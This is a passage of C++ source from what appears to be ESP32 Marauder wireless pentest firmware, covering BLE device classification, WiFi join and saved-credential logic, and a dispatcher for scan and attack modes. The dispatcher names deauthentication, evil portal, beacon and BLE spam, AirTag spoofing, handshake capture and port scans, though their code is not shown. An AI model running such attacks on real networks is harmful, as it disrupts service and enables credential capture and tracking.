      if (SD.exists("/wdg_key.txt")) {
        String contents = "";
        api_settings_file = sd_obj.getFile("/wdg_key.txt");
        while (api_settings_file.available()) {
          contents+=(char)api_settings_file.read();
        }

        while (contents.length() > 0) {
          char c = contents[contents.length() - 1];
          if (c == '\n' || c == '\r')
            contents.remove(contents.length() - 1);
          else
            break;
        }

        if (settings_obj.saveSetting<bool>(WDG_KEY_NAME, contents)) {
          sd_obj.removeFile("/wdg_key.txt");
          Serial.println("Saved WDG API Token: " + contents);
        } else {
          Serial.println("Failed to save WDG API Token");
        }
        api_settings_file.close();
      }


    }
  #endif

  #ifdef HAS_PSRAM
    mac_history = (struct mac_addr*) ps_malloc(mac_history_len * sizeof(struct mac_addr));
  #endif

  for (int i = 0; i < mac_history_len_half; i++)
    mac_entry_state[i] = 0;

  #ifdef HAS_BT
    NimBLEDevice::setScanFilterMode(CONFIG_BTDM_SCAN_DUPL_TYPE_DEVICE);
    NimBLEDevice::setScanDuplicateCacheSize(NIMBLE_DUPLICATE_CACHE_SIZE);
    NimBLEDevice::init("");
    pBLEScan = NimBLEDevice::getScan(); //create new scan
    this->ble_initialized = true;
    
    this->shutdownBLE();

    //Serial.println("Initializing WiFi...");

    esp_wifi_init(&cfg);
    #ifdef HAS_IDF_3
      esp_wifi_set_country(&country);
      esp_event_loop_create_default();
    #endif
    esp_wifi_set_mode(WIFI_AP_STA);
    esp_wifi_start();
    this->wifi_initialized = true;
    esp_wifi_get_mac(WIFI_IF_STA, this->sta_mac);
    delay(10);
    esp_wifi_get_mac(WIFI_IF_AP, this->ap_mac);
    //Serial.println("Setting MAC...");
    this->setMac();
    //Serial.println("Shutting down WiFi...");
    this->shutdownWiFi();
  #endif

  this->initWiFi(1);
}

bool WiFiScan::isMetaIdentifier(uint16_t id) {
  for(int i = 0; i < sizeof(META_IDENTIFIERS) / sizeof(META_IDENTIFIERS[0]); i++) {
    if(META_IDENTIFIERS[i] == id) return true;
  }
  return false;
}

bool WiFiScan::isBlockedIdentifier(uint16_t id) {
  for(int i = 0; i < sizeof(BLOCKED_IDENTIFIERS) / sizeof(BLOCKED_IDENTIFIERS[0]); i++) {
    if(BLOCKED_IDENTIFIERS[i] == id) return true;
  }
  return false;
}

#ifdef HAS_BT
String WiFiScan::classifyBLEDevice(MarauderBLEAdvertisedDevice* advertised_device) { // GCOVR_EXCL_LINE -- requires NimBLE hardware data.
  if (!advertised_device) return "BLE";

  #ifndef HAS_NIMBLE_2
    const uint8_t* payload = advertised_device->getPayload();
    const size_t payload_length = advertised_device->getPayloadLength();
  #else
    const std::vector<unsigned char>& payload_bytes = advertised_device->getPayload();
    const uint8_t* payload = payload_bytes.data();
    const size_t payload_length = payload_bytes.size();
  #endif

  bool find_my = advertised_device->isAdvertisingService(FMNA_SERVICE_UUID) ||
                 advertised_device->isAdvertisingService(DULT_SERVICE_UUID);
  bool flipper = false;
  if (payload) {
    for (size_t index = 0; index + 3 < payload_length; index++) {
      if ((payload[index] == 0x1E && payload[index + 1] == 0xFF &&
           payload[index + 2] == 0x4C && payload[index + 3] == 0x00) ||
          (payload[index] == 0x4C && payload[index + 1] == 0x00 &&
           payload[index + 2] == 0x12))
        find_my = true;
      if ((payload[index] == 0x81 || payload[index] == 0x82 ||
           payload[index] == 0x83) && payload[index + 1] == 0x30)
        flipper = true;
    }
  }
  if (find_my) return "FindMy";
  if (flipper) return "Flipper";

  bool meta = false;
  bool blocked = false;
  if (advertised_device->haveManufacturerData()) {
    const std::string manufacturer_data = advertised_device->getManufacturerData();
    if (manufacturer_data.length() >= 2) {
      const uint16_t identifier =
          (static_cast<uint8_t>(manufacturer_data[1]) << 8) |
          static_cast<uint8_t>(manufacturer_data[0]);
      blocked = isBlockedIdentifier(identifier);
      meta = isMetaIdentifier(identifier);
    }
  }
  if (advertised_device->haveServiceUUID()) {
    for (int index = 0; index < advertised_device->getServiceUUIDCount(); index++) {
      const String uuid = advertised_device->getServiceUUID(index).toString().c_str();
      const uint16_t identifier = extract16BitFromUUID(uuid);
      if (!identifier) continue;
      blocked = blocked || isBlockedIdentifier(identifier);
      meta = meta || isMetaIdentifier(identifier);
    }
  }
  if (meta && !blocked) return "Meta";

  String serial;
  const String name = advertised_device->getName().c_str();
  if (payload && isFlockCamera(payload, payload_length, name, &serial)) return "Flock";
  if (name.length()) return name;
  return "BLE";
}

void WiFiScan::retainBLEFoxHuntSubtype(MarauderBLEAdvertisedDevice* advertised_device, // GCOVR_EXCL_LINE -- requires NimBLE hardware data.
                                      const BleDevice& ble_device) {
  if (!advertised_device) return;

  String mac = advertised_device->getAddress().toString().c_str();
  mac.toUpperCase();

  if (ble_device.device_type == "FindMy") {
    for (int index = 0; index < airtags->size(); index++) {
      if (airtags->get(index).mac != mac) continue;
      AirTag airtag = airtags->get(index);
      airtag.rssi = ble_device.rssi;
      airtag.last_seen = ble_device.last_seen_ms;
      airtags->set(index, airtag);
      return;
    }

    AirTag airtag;
    airtag.mac = mac;
    #ifndef HAS_NIMBLE_2
      const uint8_t* payload = advertised_device->getPayload();
      const size_t payload_length = advertised_device->getPayloadLength();
      if (payload && payload_length)
        airtag.payload.assign(payload, payload + payload_length);
    #else
      airtag.payload = advertised_device->getPayload();
    #endif
    airtag.payloadSize = airtag.payload.size();
    airtag.rssi = ble_device.rssi;
    airtag.last_seen = ble_device.last_seen_ms;
    airtag.is_fmna = advertised_device->isAdvertisingService(FMNA_SERVICE_UUID);
    airtag.is_dult = advertised_device->isAdvertisingService(DULT_SERVICE_UUID);
    airtag.is_airtag = !airtag.is_fmna && !airtag.is_dult;
    airtag.device_address = advertised_device->getAddress();
    marauder::memoryGuardedAdd(airtags, airtag);
    return;
  }

  if (ble_device.device_type == "Flipper") {
    for (int index = 0; index < flippers->size(); index++) {
      if (flippers->get(index).mac != mac) continue;
      Flipper flipper = flippers->get(index);
      flipper.name = advertised_device->getName().c_str();
      flipper.rssi = ble_device.rssi;
      flipper.last_seen = ble_device.last_seen_ms;
      flippers->set(index, flipper);
      return;
    }
    Flipper flipper;
    flipper.mac = mac;
    flipper.name = advertised_device->getName().c_str();
    flipper.rssi = ble_device.rssi;
    flipper.last_seen = ble_device.last_seen_ms;
    marauder::memoryGuardedAdd(flippers, flipper);
  }
}
#endif

bool WiFiScan::isHostAlive(IPAddress ip) {
  if (ip != IPAddress(0, 0, 0, 0))
    return Ping.ping(ip, 1);  // 1 try, returns true if reply received
  else
    return false;
}

bool WiFiScan::checkMem(size_t requestedBytes) {
  return marauder::RuntimeMemoryGuard::instance().allow(requestedBytes);
}

int WiFiScan::clearList(uint8_t list_type) {
  int num_cleared = 0;

  if (list_type == CLEAR_APS) {
    num_cleared = access_points->size();
    while (access_points->size() > 0)
      access_points->remove(0);
    return num_cleared;
  }
  else if (list_type == CLEAR_IPS) {
    num_cleared = ipList->size();
    while (ipList->size() > 0)
      ipList->remove(0);
    return num_cleared;
  }
  else if (list_type == CLEAR_AT) {
    num_cleared = airtags->size();
    while (airtags->size() > 0)
      airtags->remove(0);
    return num_cleared;
  }
  else if (list_type == CLEAR_BLE) {
    num_cleared = ble_devices->size();
    while (ble_devices->size() > 0)
      ble_devices->remove(0);
    return num_cleared;
  }
  else if (list_type == CLEAR_FLIP) {
    num_cleared = flippers->size();
    while (flippers->size() > 0)
      flippers->remove(0);
    return num_cleared;
  }
  else if (list_type == CLEAR_STA) {
    num_cleared = stations->size();
    stations->clear();
    for (int i = 0; i < access_points->size(); i++)
      access_points->get(i).stations->clear();
      
    return num_cleared;
  }
  else if (list_type == CLEAR_PINE) {
    num_cleared = pinescan_trackers->size() + confirmed_pinescan->size();
    pinescan_trackers->clear();
    confirmed_pinescan->clear();
    pinescan_list_full_reported = false;
    return num_cleared;
  }
  else if (list_type == CLEAR_MULTI) {
    num_cleared = multissid_trackers->size() + confirmed_multissid->size();
    multissid_trackers->clear();
    confirmed_multissid->clear();
    multissid_list_full_reported = false;
    return num_cleared;
  }
  else if (list_type == CLEAR_SSID) {
    num_cleared = ssids->size();
    ssids->clear();
    return num_cleared;
  }
}

bool WiFiScan::addSSID(String essid) {
  //#ifndef HAS_DUAL_BAND
    ssid s = {essid, random(1, 15), {random(256), random(256), random(256), random(256), random(256), random(256)}, false};
  //#else
  //  ssid s = {essid, dual_band_channels[random(0, DUAL_BAND_CHANNELS)], {random(256), random(256), random(256), random(256), random(256), random(256)}, false};
  //#endif
  if (!marauder::memoryGuardedAdd(ssids, s)) return false;
  Serial.println(ssids->get(ssids->size() - 1).essid);

  return true;
}

int WiFiScan::generateSSIDs(int count) {
  uint8_t generated = 0;
  for (uint8_t x = 0; x < count; x++) {
    String essid = "";

    for (uint8_t i = 0; i < 6; i++)
      essid.concat(alfa[random(65)]);

    //#ifndef HAS_DUAL_BAND
      ssid s = {essid, random(1, 15), {random(256), random(256), random(256), random(256), random(256), random(256)}, false};
    //#else
    //  ssid s = {essid, dual_band_channels[random(0, DUAL_BAND_CHANNELS)], {random(256), random(256), random(256), random(256), random(256), random(256)}, false};
    //#endif
    if (!marauder::memoryGuardedAdd(ssids, s)) break;
    ++generated;
    Serial.println(ssids->get(ssids->size() - 1).essid);
  }

  return generated;
}

void WiFiScan::setNetworkInfo() {
  this->ip_addr = WiFi.localIP();
  this->gateway = WiFi.gatewayIP();
  this->subnet = WiFi.subnetMask();
}

void WiFiScan::showNetworkInfo(bool show_display) { // GCOVR_EXCL_LINE -- host tests have no TFT.
  Serial.print(F("IP address: "));
  Serial.println(this->ip_addr);
  Serial.print(F("Gateway: "));
  Serial.println(this->gateway);
  Serial.print(F("Netmask: "));
  Serial.println(this->subnet);
  Serial.print(F("MAC: "));
  Serial.println(WiFi.macAddress());

  #ifdef HAS_SCREEN
  if (show_display) { // GCOVR_EXCL_LINE
    display_obj.tft.println("\nConnected!");
    display_obj.tft.print("IP address: ");
    display_obj.tft.println(this->ip_addr);
    display_obj.tft.print("Gateway: ");
    display_obj.tft.println(this->gateway);
    display_obj.tft.print("Netmask: ");
    display_obj.tft.println(this->subnet);
    display_obj.tft.print("MAC: ");
    display_obj.tft.println(screenMac(WiFi.macAddress()));
    display_obj.tft.println("Returning...");
    delay(2000);
  } // GCOVR_EXCL_LINE
  #endif
}

// GCOVR_EXCL_START -- scanner presentation requires the hardware TFT renderer.
void WiFiScan::resetNetworkScanDisplay(const String& target_line, const String& status_line) {
  this->network_scan_result_count = 0;

  #ifdef HAS_SCREEN
    // Scanner output uses the shared scrolling renderer. Reset its retained
    // rows and the TFT content so connection-dialog text cannot leak through.
    display_obj.display_buffer->clear();
    #ifdef SCREEN_BUFFER
      display_obj.screen_buffer->clear();
    #endif
    uint16_t content_top = TFT_HEIGHT / 6;
    #ifdef HAS_TOUCH
      content_top = (TFT_HEIGHT / 6) * 1.3;
    #endif
    #ifdef MARAUDER_PANCAKE
      content_top = display_obj.TOP_FIXED_AREA_2;
    #endif
    display_obj.tft.fillRect(0, content_top, TFT_WIDTH, TFT_HEIGHT - content_top, TFT_BLACK);
    display_obj.tft.setFreeFont(NULL);
    display_obj.tft.setTextSize(1);
    display_obj.tft.setTextWrap(false);
    display_obj.queueLine(String(WHITE_KEY) + target_line);
    display_obj.queueLine(String(CYAN_KEY) + status_line);
  #endif
}

void WiFiScan::addNetworkScanDisplayResult(const String& result_line) {
  this->network_scan_result_count++;
  #ifdef HAS_SCREEN
    display_obj.queueLine(String(GREEN_KEY) + result_line);
  #endif
}

void WiFiScan::finishNetworkScanDisplay(const String& result_label) {
  #ifdef HAS_SCREEN
    display_obj.queueLine(
      String(CYAN_KEY) + "Done - " + String(this->network_scan_result_count) + " " + result_label
    );
  #endif
}
// GCOVR_EXCL_STOP

bool WiFiScan::joinWiFi(String ssid, String password, bool gui, bool save_credential) {
  static const char * btns[] ={text16, ""};
  int count = 0;
  
  if ((WiFi.status() == WL_CONNECTED) && (ssid == connected_network) && (ssid != "")) {
    this->wifi_initialized = true;
    this->currentScanMode = WIFI_CONNECTED;
    return true;
  }
  else if (WiFi.status() == WL_CONNECTED) {
    //Serial.println(F("Already connected. Disconnecting..."));
    WiFi.disconnect();
  }

  WiFi.disconnect(true);
  delay(100);
  WiFi.mode(WIFI_MODE_STA);

  //esp_wifi_set_mode(WIFI_IF_STA);

  this->setMac();
    
  WiFi.begin(ssid.c_str(), password.c_str());

  #ifdef HAS_SCREEN
    if (gui) {
      display_obj.clearScreen();
      display_obj.tft.setCursor(0, TFT_HEIGHT / 2);
      display_obj.tft.setTextSize(1);
      display_obj.tft.print("Connecting");
      display_obj.tft.setTextWrap(true, false);
      #ifdef MARAUDER_POOM
        display_obj.tft.display(true);
      #endif
    }
  #endif

  Serial.print(F("Connecting to WiFi"));
  while (WiFi.status() != WL_CONNECTED) {
    delay(500);
    Serial.print(F("."));
    #ifdef HAS_SCREEN
      if (gui) {
        display_obj.tft.print(".");
        #ifdef MARAUDER_POOM
          display_obj.tft.display(true);
        #endif
      }
    #endif
    count++;
    if (count == 20)
    {
      Serial.println(F("\nCould not connect to WiFi network"));
      #ifdef HAS_SCREEN
        if (gui) {
          display_obj.tft.println("\nFailed to connect");
          #ifdef MARAUDER_POOM
            display_obj.tft.display(true);
          #endif
          delay(1000);
        }
      #endif
      this->wifi_initialized = true;
      this->StartScan(WIFI_SCAN_OFF, TFT_BLACK);
      #ifdef HAS_SCREEN
        display_obj.tft.setTextWrap(false, false);
      #endif
      return false;
    }
  }
  this->connected_network = ssid;
  this->setNetworkInfo();
  if (gui) 
    this->showNetworkInfo();

  this->wifi_initialized = true;
  #ifndef HAS_TOUCH
    this->currentScanMode = WIFI_CONNECTED;
    #ifdef HAS_SCREEN
      display_obj.tft.setTextWrap(false, false);
    #endif
  #endif

  if (save_credential) {
    WifiCredentialSaveResult save_result = settings_obj.saveWifiCredential(ssid, password);
    if (save_result == WIFI_CREDENTIAL_FULL) {
      ssid.toCharArray(this->pending_wifi_ssid, sizeof(this->pending_wifi_ssid));
      password.toCharArray(this->pending_wifi_password, sizeof(this->pending_wifi_password));
      this->pending_wifi_credential = true;
    }
  }

  return true;
}

bool WiFiScan::joinSavedWiFi(bool gui) {
  const uint8_t count = settings_obj.getSavedWifiCount();
  if (count == 0) {
    Serial.println(F("There are no saved WiFi credentials"));
    #if defined(HAS_SCREEN) && defined(MARAUDER_POOM)
      if (gui) {
        display_obj.clearScreen();
        display_obj.tft.setTextColor(TFT_WHITE, TFT_BLACK);
        display_obj.tft.drawCentreString("No saved WiFi", SCREEN_WIDTH / 2, 22, 1);
        display_obj.tft.display(true);
        delay(1000);
      }
    #endif
    return false;
  }

  #ifdef HAS_SCREEN
    if (gui) {
      display_obj.clearScreen();
      display_obj.tft.setTextWrap(false);
      display_obj.tft.setTextSize(1);
      display_obj.tft.setTextColor(TFT_CYAN, TFT_BLACK);
      display_obj.tft.setCursor(0, SCREEN_HEIGHT / 3);
      display_obj.tft.println(F("Scanning for saved WiFi..."));
      #ifdef MARAUDER_POOM
        display_obj.tft.display(true);
      #endif
    }
  #endif

  WiFi.disconnect(true);
  delay(100);
  WiFi.mode(WIFI_MODE_STA);
  const int16_t network_count = WiFi.scanNetworks(false, true, false, 80);

  // Keep only profile indexes and signal strengths. Credentials are loaded
  // transiently when a connection is actually attempted, and scan results are
  // released before association.
  uint8_t visible_indexes[MAX_SAVED_WIFI_PROFILES] = {0};
  int32_t visible_rssi[MAX_SAVED_WIFI_PROFILES] = {0};
  bool visible[MAX_SAVED_WIFI_PROFILES] = {false};
  uint8_t visible_count = 0;

  if (network_count > 0) {
    for (uint8_t profile_index = 0; profile_index < count; profile_index++) {
      String saved_ssid;
      String saved_password;
      if (!settings_obj.loadSavedWifiCredential(profile_index, saved_ssid, saved_password))
        continue;

      int32_t best_rssi = INT32_MIN;
      for (int16_t network_index = 0; network_index < network_count; network_index++) {
        if (saved_ssid == WiFi.SSID(network_index) && WiFi.RSSI(network_index) > best_rssi)
          best_rssi = WiFi.RSSI(network_index);
      }
      if (best_rssi == INT32_MIN)
        continue;

      visible[profile_index] = true;
      uint8_t insert_at = visible_count;
      while (insert_at > 0 && best_rssi > visible_rssi[insert_at - 1]) {
        visible_indexes[insert_at] = visible_indexes[insert_at - 1];
        visible_rssi[insert_at] = visible_rssi[insert_at - 1];
        insert_at--;
      }
      visible_indexes[insert_at] = profile_index;
      visible_rssi[insert_at] = best_rssi;
      visible_count++;
    }
  }
  WiFi.scanDelete();

  auto try_profile = [this, gui](uint8_t profile_index, uint8_t attempt, uint8_t attempts, bool fallback) {
    String ssid;
    String password;
    if (!settings_obj.loadSavedWifiCredential(profile_index, ssid, password))
      return false;

    Serial.println("Trying saved WiFi: " + ssid);
    #ifdef HAS_SCREEN
      if (gui) {
        display_obj.clearScreen();
        display_obj.tft.setTextWrap(false);
        display_obj.tft.setTextSize(1);
        display_obj.tft.setTextColor(TFT_CYAN, TFT_BLACK);
        display_obj.tft.setCursor(0, SCREEN_HEIGHT / 3);
        display_obj.tft.println((fallback ? String("Fallback ") : String("Trying ")) + String(attempt) + "/" + String(attempts));
        display_obj.tft.println(screenName(ssid));
        #ifdef MARAUDER_POOM
          display_obj.tft.display(true);
        #endif
      }
    #endif

    if (this->joinWiFi(ssid, password, false, false)) {
      settings_obj.markSavedWifiSuccessful(profile_index);
      Serial.println("Connected to saved WiFi: " + ssid);
      #ifdef HAS_SCREEN
        if (gui) {
          display_obj.clearScreen();
          display_obj.tft.setCursor(0, SCREEN_HEIGHT / 3);
          display_obj.tft.setTextColor(TFT_GREEN, TFT_BLACK);
          display_obj.tft.println(F("Connected:"));
          display_obj.tft.println(screenName(ssid));
          #ifdef MARAUDER_POOM
            display_obj.tft.display(true);
          #endif
          delay(1000);
        }
      #endif
      return true;
    }
    return false;
  };

  // The usual path tries only visible profiles, strongest first. Profile order
  // breaks equal-RSSI ties because insertion above is stable.
  for (uint8_t i = 0; i < visible_count; i++) {
    if (try_profile(visible_indexes[i], i + 1, visible_count, false))
      return true;
  }

  // Preserve support for hidden SSIDs and transient scan failures. If visible
  // candidates failed, do not retry them during this fallback pass.
  const uint8_t fallback_count = count - visible_count;
  uint8_t fallback_attempt = 0;
  for (uint8_t profile_index = 0; profile_index < count; profile_index++) {
    if (visible[profile_index])
      continue;
    fallback_attempt++;
    if (try_profile(profile_index, fallback_attempt, fallback_count, true))
      return true;
  }

  Serial.println(F("Could not connect to any saved WiFi network"));
  #ifdef HAS_SCREEN
    if (gui) {
      display_obj.clearScreen();
      display_obj.tft.setTextWrap(false);
      display_obj.tft.setTextSize(1);
      display_obj.tft.setTextColor(TFT_RED, TFT_BLACK);
      display_obj.tft.drawCentreString("Saved WiFi failed", SCREEN_WIDTH / 2, 22, 1);
      #ifdef MARAUDER_POOM
        display_obj.tft.display(true);
      #endif
      delay(1000);
    }
  #endif
  return false;
}

bool WiFiScan::hasPendingWifiCredential() const {
  return this->pending_wifi_credential;
}

bool WiFiScan::savePendingWifiCredential(uint8_t replace_index) {
  if (!this->pending_wifi_credential)
    return false;
  WifiCredentialSaveResult result = settings_obj.saveWifiCredential(
    String(this->pending_wifi_ssid),
    String(this->pending_wifi_password),
    replace_index
  );
  if (result == WIFI_CREDENTIAL_ERROR || result == WIFI_CREDENTIAL_FULL)
    return false;
  this->discardPendingWifiCredential();
  return true;
}

void WiFiScan::discardPendingWifiCredential() {
  memset(this->pending_wifi_ssid, 0, sizeof(this->pending_wifi_ssid));
  memset(this->pending_wifi_password, 0, sizeof(this->pending_wifi_password));
  this->pending_wifi_credential = false;
}

bool WiFiScan::startWiFi(String ssid, String password, bool gui) {
  static const char * btns[] ={text16, ""};
  int count = 0;
  
  if ((WiFi.status() == WL_CONNECTED) && (ssid == connected_network) && (ssid != "")) {
    this->wifi_initialized = true;
    this->currentScanMode = WIFI_CONNECTED;
    return true;
  }
  else if (WiFi.status() == WL_CONNECTED) {
    //Serial.println(F("Already connected. Disconnecting..."));
    WiFi.disconnect();
  }

  WiFi.disconnect(true);
  delay(100);
  WiFi.mode(WIFI_MODE_AP);


  this->setMac();

  eventId = WiFi.onEvent(WiFiScan::onWiFiEvent);
    
  if (password != "")
    WiFi.softAP(ssid.c_str(), password.c_str());
  else
    WiFi.softAP(ssid.c_str());

  #ifdef HAS_SCREEN
    if (gui) {
      display_obj.clearScreen();
      display_obj.tft.setCursor(0, TFT_HEIGHT / 2);
      display_obj.tft.setTextSize(1);
      display_obj.tft.print("Starting");
      display_obj.tft.setTextWrap(true, false);
    }
  #endif

  Serial.print(F("Started WiFi"));
  
  this->connected_network = ssid;
  this->setNetworkInfo();
  
  this->showNetworkInfo();

  this->wifi_initialized = true;
  this->currentScanMode = WIFI_CONNECTED;
  #ifdef HAS_SCREEN
    display_obj.tft.setTextWrap(false, false);
  #endif

  return true;
}

// Apply WiFi settings
void WiFiScan::initWiFi(uint8_t scan_mode) {
  // Set the channel
  if (scan_mode != WIFI_SCAN_OFF) {
    //Serial.println(F("Initializing WiFi settings..."));
    this->changeChannel();
  
    this->force_pmkid = settings_obj.loadSetting<bool>(text_table4[5]);
    this->force_probe = settings_obj.loadSetting<bool>(text_table4[6]);
    this->save_pcap = settings_obj.loadSetting<bool>(text_table4[7]);
    this->ep_deauth = settings_obj.loadSetting<bool>("EPDeauth");
    //Serial.println(F("Initialization complete"));
  }
}

bool WiFiScan::scanning() {
  if (this->currentScanMode == WIFI_SCAN_OFF)
    return false;
  else
    return true;
}

// Function to prepare to run a specific scan
void WiFiScan::StartScan(uint8_t scan_mode, uint16_t color) {  
  #if defined(HAS_CSI_MOTION)
    if (scan_mode == WIFI_SCAN_OFF &&
        currentScanMode == WIFI_SCAN_CSI_MOTION) {
      csi_motion_obj.stop();
      currentScanMode = WIFI_SCAN_OFF;
      return;
    }
  #endif
  this->initWiFi(scan_mode);
  if (scan_mode == WIFI_SCAN_OFF) {
    #ifdef HAS_ACT_LED
      digitalWrite(ACT_LED_PIN, LOW);
    #endif
    StopScan(scan_mode);
  } else {
    #ifdef HAS_ACT_LED
      digitalWrite(ACT_LED_PIN, HIGH);
    #endif
  }

  if (scan_mode == WIFI_SCAN_PROBE)
    RunProbeScan(scan_mode, color);
  else if ((scan_mode == WIFI_SCAN_SAE_COMMIT) || (scan_mode == WIFI_ATTACK_SAE_COMMIT) ||
           (scan_mode == WIFI_ATTACK_COOKIE_GUZZLER))
    RunSAEScan(scan_mode, color);
  else if (scan_mode == WIFI_ATTACK_DOPPELGANGER)
    RunDoppelScan(scan_mode, color);
  else if (scan_mode == WIFI_SCAN_DETECT_FOLLOW) {
    #ifdef HAS_BT
      RunBluetoothScan(scan_mode, color);
    #endif
    RunProbeScan(scan_mode, color);
  }
  else if ((scan_mode == REMOTE_ID_SCAN_ALL) ||
           (scan_mode == REMOTE_ID_SCAN_TARGET)) {
    RunRemoteIdScan(scan_mode, color);
  }
  else if (scan_mode == WIFI_SCAN_EVIL_PORTAL)
    RunEvilPortal(scan_mode, color);
  else if (scan_mode == WIFI_SCAN_EAPOL)
    RunEapolScan(scan_mode, color);
  else if (scan_mode == WIFI_SCAN_ACTIVE_EAPOL)
    RunEapolScan(scan_mode, color);
  else if (scan_mode == WIFI_SCAN_ACTIVE_LIST_EAPOL)
    RunEapolScan(scan_mode, color);
  else if (scan_mode == WIFI_SCAN_AP)
    RunBeaconScan(scan_mode, color);
  else if (scan_mode == WIFI_SCAN_WAR_DRIVE) {
    this->reloadGeofences();
    this->geofence_paused = false;
    this->active_geofence_name = "";
    #ifdef HAS_BT
      RunBluetoothScan(scan_mode, color);
    #endif
    RunBeaconScan(scan_mode, color);
    // Evaluate only after RunBeaconScan establishes the wardrive display.
    // Drawing a status screen before that left its text size active and
    // corrupted the wardrive status-bar typography.
    this->updateGeofenceState(true);
  }
  else if (scan_mode == WIFI_SCAN_SIG_STREN)
    RunRawScan(scan_mode, color);    
  else if (scan_mode == WIFI_SCAN_RAW_CAPTURE)
    RunRawScan(scan_mode, color);
  else if (scan_mode == WIFI_SCAN_AP_STA)
    RunAPScan(scan_mode, color);
  else if (scan_mode == WIFI_SCAN_PWN)
    RunPwnScan(scan_mode, color);
  else if (scan_mode == WIFI_SCAN_PINESCAN)
    RunPineScan(scan_mode, color);
  else if (scan_mode == WIFI_SCAN_MULTISSID)
    RunMultiSSIDScan(scan_mode, color);
  else if (scan_mode == WIFI_SCAN_DEAUTH)
    RunDeauthScan(scan_mode, color);
  else if (scan_mode == WIFI_PACKET_MONITOR) {
    #ifdef HAS_SCREEN
      RunPacketMonitor(scan_mode, color);
    #endif
  }
  else if ((scan_mode == WIFI_SCAN_CHAN_ANALYZER) ||
          (scan_mode == WIFI_SCAN_PACKET_RATE) ||
          (scan_mode == WIFI_SCAN_CHAN_ACT)) {
    //#ifdef HAS_SCREEN
      RunPacketMonitor(scan_mode, color);
    //#endif
  }
  else if (scan_mode == WIFI_ATTACK_BEACON_LIST)
    this->startWiFiAttacks(scan_mode, color, text_table1[50]);
  else if (scan_mode == WIFI_ATTACK_BEACON_SPAM)
    this->startWiFiAttacks(scan_mode, color, text_table1[51]);
  else if (scan_mode == WIFI_ATTACK_CSA)
    this->startWiFiAttacks(scan_mode, color, "CSA Attack");
  else if (scan_mode == WIFI_ATTACK_QUIET)
   this->startWiFiAttacks(scan_mode, color, "Quiet Attack");
  else if (scan_mode == WIFI_ATTACK_RICK_ROLL)
    this->startWiFiAttacks(scan_mode, color, text_table1[52]);
  else if (scan_mode == WIFI_ATTACK_FUNNY_BEACON)
    this->startWiFiAttacks(scan_mode, color, text1_67);
  else if (scan_mode == WIFI_ATTACK_AUTH)
    this->startWiFiAttacks(scan_mode, color, text_table1[53]);
  else if (scan_mode == WIFI_ATTACK_DEAUTH)
    this->startWiFiAttacks(scan_mode, color, text_table4[8]);
  else if (scan_mode == WIFI_ATTACK_DEAUTH_MANUAL)
    this->startWiFiAttacks(scan_mode, color, text_table4[8]);
  else if (scan_mode == WIFI_ATTACK_DEAUTH_TARGETED)
    this->startWiFiAttacks(scan_mode, color, text_table4[47]);
  else if (scan_mode == WIFI_ATTACK_BAD_MSG_TARGETED)
    this->startWiFiAttacks(scan_mode, color, "Bad Msg Targ");
  else if (scan_mode == WIFI_ATTACK_BAD_MSG)
    this->startWiFiAttacks(scan_mode, color, "Bad Msg");
  else if (scan_mode == WIFI_ATTACK_SLEEP)
    this->startWiFiAttacks(scan_mode, color, "Sleep");
  else if (scan_mode == WIFI_ATTACK_SLEEP_TARGETED)
    this->startWiFiAttacks(scan_mode, color, "Sleep Targeted");
  else if (scan_mode == WIFI_ATTACK_AP_SPAM)
    this->startWiFiAttacks(scan_mode, color, " AP Beacon Spam ");
  else if ((scan_mode == BT_SCAN_ALL) ||
          (scan_mode == BT_SCAN_IBEACON) ||
          (scan_mode == BT_SCAN_FOX_HUNT) ||
          (scan_mode == BT_SCAN_RAYBAN) ||
          (scan_mode == BT_SCAN_AIRTAG) ||
          (scan_mode == BT_SCAN_AIRTAG_MON) ||
          (scan_mode == BT_SCAN_FLIPPER) ||
          (scan_mode == BT_SCAN_FLOCK) ||
          (scan_mode == BT_SCAN_ANALYZER) ||
          (scan_mode == BT_SCAN_SIMPLE) ||
          (scan_mode == BT_SCAN_SIMPLE_TWO)) {
    if (scan_mode == BT_SCAN_FLOCK)
      this->RunProbeScan(scan_mode, color);

    #ifdef HAS_BT
      RunBluetoothScan(scan_mode, color);
    #endif
  }
  else if (scan_mode == BT_ATTACK_FINDMY_LIVE) {
    #ifdef HAS_BT
      this->RunFindMyLive(scan_mode, color);
    #endif
  }
  else if ((scan_mode == BT_ATTACK_SOUR_APPLE) ||
           (scan_mode == BT_ATTACK_APPLE_JUICE)) {
    #ifdef HAS_BT
      RunSourApple(scan_mode, color);
    #endif
  }
  else if ((scan_mode == BT_ATTACK_SWIFTPAIR_SPAM) || 
           (scan_mode == BT_ATTACK_SPAM_ALL) ||
           (scan_mode == BT_ATTACK_SAMSUNG_SPAM) ||
           (scan_mode == BT_ATTACK_GOOGLE_SPAM) ||
           (scan_mode == BT_ATTACK_FLIPPER_SPAM) ||
           (scan_mode == BT_SPOOF_AIRTAG)) {
    #ifdef HAS_BT
      RunSwiftpairSpam(scan_mode, color);
    #endif
  }
  else if (scan_mode == BT_ATTACK_BLERP_CHECK) {
    #ifdef HAS_BT
      blerp_obj.StartScan(scan_mode, color);
    #endif
  }
  else if (scan_mode == BT_SCAN_SKIMMERS) {
    #ifdef HAS_BT
      RunBluetoothScan(scan_mode, color);
    #endif
  }
  else if (scan_mode == WIFI_SCAN_GPS_NMEA){
    #ifdef HAS_GPS
      gps_obj.enable_queue();
    #endif
  }
  else if (scan_mode == GPS_TRACKER) {
    RunSetupGPSTracker(scan_mode);
  }
  else if (scan_mode == GPS_POI) {
    RunSetupGPSTracker(scan_mode);
  }
  else if (scan_mode == WIFI_PING_SCAN)
    RunPingScan(scan_mode, color);
  else if (scan_mode == WIFI_ARP_SCAN)
    RunPingScan(scan_mode, color);
  else if (scan_mode == WIFI_PORT_SCAN_ALL)
    RunPortScanAll(scan_mode, color);
  else if (scan_mode == WIFI_SCAN_SSH)
    RunPortScanAll(scan_mode, color);
  else if (scan_mode == WIFI_SCAN_TELNET)
    RunPortScanAll(scan_mode, color);
  else if (scan_mode == WIFI_SCAN_SMTP)
    RunPortScanAll(scan_mode, color);
  else if (scan_mode == WIFI_SCAN_DNS)
    RunPortScanAll(scan_mode, color);
  else if (scan_mode == WIFI_SCAN_HTTP)
    RunPortScanAll(scan_mode, color);
  else if (scan_mode == WIFI_SCAN_HTTPS)
    RunPortScanAll(scan_mode, color);
  else if (scan_mode == WIFI_SCAN_RDP)
    RunPortScanAll(scan_mode, color);
  else {
    #ifdef HAS_ACT_LED
      digitalWrite(ACT_LED_PIN, LOW);
    #endif
  }

